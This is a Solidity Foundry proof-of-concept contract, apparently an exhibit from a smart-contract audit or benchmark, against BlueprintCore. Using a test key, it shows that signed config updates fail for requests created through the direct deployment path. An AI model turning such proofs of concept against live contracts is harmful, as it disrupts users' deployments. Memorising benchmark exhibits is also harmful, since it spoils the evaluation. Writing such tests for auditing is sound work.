// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_293_L01_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        address user = vm.addr(PK);
        _setupPayment();

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 req1 = _createNormalRequest(user, pid1);
        string memory cfg1 = "cfg1";
        bytes memory sig1 = _signUpdate(pid1, cfg1);
        bytes memory data1 = abi.encodeCall(
            BlueprintCore.updateWorkerDeploymentConfigWithSig,
            (address(mockToken), pid1, req1, cfg1, sig1)
        );
        vm.prank(user);
        bool okBefore = _probe("updateWorkerDeploymentConfigWithSig", address(blueprint), data1);
        assertTrue(okBefore, "normal update failed");

        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req2 = _createDirectRequest(user, pid2);
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid2, req2);

        string memory cfg2 = "cfg2";
        bytes memory sig2 = _signUpdate(pid2, cfg2);
        bytes memory data2 = abi.encodeCall(
            BlueprintCore.updateWorkerDeploymentConfigWithSig,
            (address(mockToken), pid2, req2, cfg2, sig2)
        );
        vm.prank(user);
        bool okAfter = _probe("updateWorkerDeploymentConfigWithSig", address(blueprint), data2);
        assertFalse(okAfter, "direct-created request update succeeded");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _createNormalRequest(address user, bytes32 pid) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createAgentWithToken(pid, "proposal1", workerAddress, "server1", address(mockToken));
    }

    function _createDirectRequest(address user, bytes32 pid) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(pid, "proposal2", "server2");
    }

    function _signUpdate(bytes32 pid, string memory cfg) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
